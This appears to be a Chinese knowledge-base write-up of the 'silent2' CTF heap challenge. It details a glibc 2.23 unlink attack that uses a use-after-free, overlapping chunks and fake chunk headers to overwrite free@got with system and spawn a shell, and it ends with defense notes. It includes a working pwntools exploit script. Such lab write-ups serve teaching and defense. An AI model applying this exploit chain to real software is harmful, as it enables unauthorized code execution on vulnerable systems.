---
id: binary-pwn-heap-silent2-no-show-uaf-large-chunk-overlap-unlink-freegot-system
title: 无 show 函数 + UAF 的 0x100 堆题（silent2）：free 两块后申请 0x210 大块回填并构造两个 fake chunk，double free 触发 unlink 改全局指针，free@got 写 system 后 free /bin/sh 块起 shell
type: scenario
domain: binary
path: binary/pwn/heap
technique: silent2-no-show-uaf-large-chunk-overlap-unlink-freegot-system
tags:
- pwn
- heap
- unlink
- uaf
- double-free
- fake-chunk
- overlap
- got
- free-got
- system
- glibc-2.23
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: V1296
  verified_at: '2026-12-15T07:26:00+08:00'
  notes: 已对照原文与截图核对：无 show、UAF、create(0x210) 回填 3/4 号块并构造两个 fake chunk、double free 触发 unlink、free@got 写程序内 system 后 free /bin/sh 均与原文 exp/截图一致；原文未标注受影响版本。
url: /docs/binary/pwn/heap/binary-pwn-heap-silent2-no-show-uaf-large-chunk-overlap-unlink-freegot-system/
draft: false
kb_aliases:
- silent2
- 无 show 堆题 unlink
- UAF 大块重叠 unlink
- double free 触发 unlink
- free@got system
- 0x210 重叠 fake chunk
---

## 一句话结论

没有输出/打印函数的 create/modify/delete 菜单堆题（有 UAF）也能打 unlink：先建 5 个 0x100 chunk（其中一个写 `/bin/sh`），free 掉相邻的 3、4 号块后再 `create(0x210)`——大块回收到合并后的 0x220 空洞里，用可控内容在块内构造一个 `size=0x101` 的 fake chunk（fd/bk 取 `p_addr-0x18`/`p_addr-0x10` 自指）和一个紧随其后的 fake chunk2（prev_size=0x100、size=0x110 清掉 PREV_INUSE），再 `delete(4)` 触发向后合并 unlink：全局指针槽被改成指向 chunk0 的指针槽（0x6020c0），`modify(3,…)` 把 `free@got` 写进该槽、`modify(0,…)` 把 `free@got` 改成程序内的 system，最后 `delete(2)` 让 `free("/bin/sh")` 变 `system("/bin/sh")` 起 shell。

## 原理

- **题目形状**：checksec 为 Partial RELRO、Canary、NX、No PIE；菜单只有 create(size, content) / delete(idx) / modify(idx, content1, content2)，**没有 show/puts 泄露接口**。没有泄露就不能走「泄 libc → 改 hook」，但程序自带可调用的 `system` 函数（符号 func_addr=0x4009c0），`free@got` 可写（Partial RELRO）→ 目标是把 `free@got` 改成 `system`。
- **UAF + 大块重叠**：先 `create(0x100,...)` ×5（0~4），chunk2 写 `/bin/sh\x00`。`delete(3); delete(4)` 后两个相邻 0x110 块合并成一个 0x220 的 unsorted 空闲块；再 `create(0x210, payload)`，`malloc(0x210)` 从该空闲块切出（内容仍可被我们的 payload 覆盖），也就是拿回了覆盖 3、4 号原地址的大块——形成「大块覆盖两个旧 chunk」的重叠布局。
- **两个 fake chunk 的构造**：`payload = p64(0) + p64(0x101) + p64(p_addr-0x18) + p64(p_addr-0x10) + 'A'*(0x100-0x20) + p64(0x100) + p64(0x210-0x100)`：
  - 开头 0x20 字节是 fake chunk1 的头（`size=0x101`，fd/bk 为 `p_addr-0x18`/`p_addr-0x10`，p_addr=0x6020d8 是全局里保存该块地址的指针槽，满足 `FD->bk == P && BK->fd == P` 自指）；
  - 中间 `'A'*(0x100-0x20)` 填充到偏移 0x100；
  - 偏移 0x100 写 `0x100` 作下一个 chunk 的 `prev_size`（指向 fake chunk1 的大小）；
  - 再写 `0x210-0x100 = 0x110` 作下一个 chunk 的 size，且低 bit 为 0，**清掉 PREV_INUSE** —— 满足 `fake_chunk1 + fake_chunk2 = 0x210 大块`。
- **double free 触发 unlink**：`delete(4)` 再释放 4 号（同一地址仍在重叠区域），free 看到前块空闲（PREV_INUSE=0）→ 按 prev_size=0x100 回退到 fake chunk1 做**向后合并** → `unlink(fake chunk1)`。检查通过后，unlink 把全局槽 `*(p_addr)` 改成 `p_addr-0x18`（=0x6020c0，即 chunk0 的指针槽）。
- **改 free@got 为 system**：此时 `modify(3, ...)` 写入的是被改写的指针指向的槽（0x6020c0 的堆基数组槽），把 `free@got`（0x602018）写进该槽；随后 `modify(0, ...)` 把 `free@got` 的前 6 字节写成 `func_addr`（system）；`delete(2)` 对 `/bin/sh` 块调用 free → 实际执行 `system("/bin/sh")` 起 shell。
- **为什么不需要泄露**：全程只用程序自带的 system 地址（No PIE）+ 可写 GOT，不依赖 libc 基址；原题无输出函数，所以用「free@got=system」这条不泄露的链路替代常见的「free@got=puts@plt 泄露 → hook」链路。

## 触发条件

- 存在 create/delete/modify 且 modify/delete 可用到已释放 chunk 的 UAF；无 show 也可完成（不需要泄露）。
- 程序 Partial RELRO（GOT 可写）、No PIE，且二进制内有可直接调用的 `system`（或 `execve` 等）函数。
- 至少能申请到足以覆盖被释放两块的大块（如 0x210），并能在其中构造 fake chunk 头与后续 chunk 的 prev_size/size。
- glibc 为旧版本（无 2.29+ 的 prev_size 一致性校验、无 safe-linking/tcache 干扰），unlink 检查可被自指 fd/bk 绕过。

## 利用步骤

1. `create(0x100, 'AAAA')`、`create(0x100, 'BBBB')`、`create(0x100, '/bin/sh\x00')`、`create(0x100, 'DDDD')`、`create(0x100, 'EEEEE')`（下标 0~4）。
2. `delete(3); delete(4)` —— 两个 0x110 相邻块合并进 unsorted。
3. `create(0x210, payload)`：`payload = p64(0)+p64(0x101)+p64(0x6020d8-0x18)+p64(0x6020d8-0x10)+'A'*(0x100-0x20)+p64(0x100)+p64(0x110)`，大块回收到空洞并在其中构造 fake chunk1 + 占位 fake chunk2（0x110 清 PREV_INUSE）。
4. `delete(4)`（double free 同一地址）→ 向后合并 unlink(fake chunk1)，全局槽被写成 0x6020c0。
5. `modify(3, p64(0x602018)[0:4], '1111')` → 把 `free@got` 写入 0x6020c0 的槽（即让某索引指向 free@got）；`modify(0, p64(0x4009c0)[0:6], '2222')` → 把 `free@got` 改成 system。
6. `delete(2)` → `free("/bin/sh")` 变成 `system("/bin/sh")`，起 shell。
7. 原文 exp 开头 `p.recvuntil('king')` 跳过自建 banner.txt 的回显（题目无输出函数，此为题面自带的固定输出）。

## PoC

```python
# 原文 exp 关键片段（amd64, Partial RELRO, No PIE）
def create(size, content):
    p.sendline('1'); p.sendline(str(size)); p.send(content)
def modify(idx, content1, content2):
    p.sendline('3'); p.sendline(str(idx)); p.send(content1); p.send(content2)
def delete(idx):
    p.sendline('2'); p.sendline(str(idx))

p.recvuntil('king')

func_addr = 0x4009C0        # 程序内 system 地址
free_got_plt = 0x602018
p_addr = 0x6020D8           # 保存大块地址的全局指针槽

create(0x100, 'AAAA')
create(0x100, 'BBBB')
create(0x100, '/bin/sh\x00')
create(0x100, 'DDDD')
create(0x100, 'EEEEE')

delete(3)
delete(4)
payload = p64(0) + p64(0x101) + p64(p_addr - 0x18) + p64(p_addr - 0x10)
payload += 'A' * (0x100 - 0x20) + p64(0x100) + p64(0x210 - 0x100)
create(0x210, payload)
delete(4)                                     # double free 触发 unlink
modify(3, p64(free_got_plt)[0:4], '1111')     # 指针槽 → free@got
modify(0, p64(func_addr)[0:6], '2222')        # free@got → system
delete(2)                                     # system('/bin/sh')
```

## 变体与关联

- 同 unlink 自指绕过的其它题型：[[binary-pwn-heap-bamboobox-change-overflow-unlink-global-ptr-got-onegadget]]（堆溢出改 chunk 头）、[[binary-pwn-heap-offbyone-unlink-check-bypass-descptr-rewrite-arb-rw-freehook-system]]（off-by-one 清 PREV_INUSE）、[[binary-pwn-heap-size-zero-underflow-read-loop-unlink-got]]（读取循环下溢造成溢出）。
- 「无 show 堆题」其它思路：[[binary-pwn-heap-no-show-fastbin-unsorted-overlap-stdout-bruteforce-malloc-hook]]（stdout 爆破）、[[binary-pwn-heap-uaf-largebin-header-barrier-description-leak-top-freehook]]。
- 「free@got=system」类收尾：[[binary-pwn-heap-glibc223-unsafe-unlink-chunks-array-got-system]]（free@got=puts@plt 泄露再 system）。
- 变体：若程序没有内置 system，可改 `free@got=puts@plt` 泄露后再写 system；在本例无 show 的场景下也可改 `free@got=system` 直接执行 `/bin/sh`；也可把 fake chunk 做在其它可覆盖区域。
- 边界：依赖 UAF 能对已释放块改写（modify 不检查释放状态）；需要 glibc 旧版本及可写 GOT；tcache 存在时 0x100 块会进 tcache，布局需重新调整。

## 检测与防御

- 修复：free 后置空指针并在 modify/delete 校验冻结；malloc 分配记录长度并校验；开启 PIE、Full RELRO、ASLR；使用带大小一致性校验的 glibc。
- 检测信号：对已释放 chunk 的 modify；`free@got` 被写入 0x4009xx 程序内地址；chunk 头出现 `size=0x101`/`prev_size=0x100`、`0x110` 等伪造值；double free 同一地址；unlink 合并出跨越原 chunk 范围的 0x210 块。
- 加固：malloc_printerr 告警 "corrupted double-linked list"；对菜单指针数组做指针合法性校验；`free@got` 运行时完整性监控（GOT 保护）。
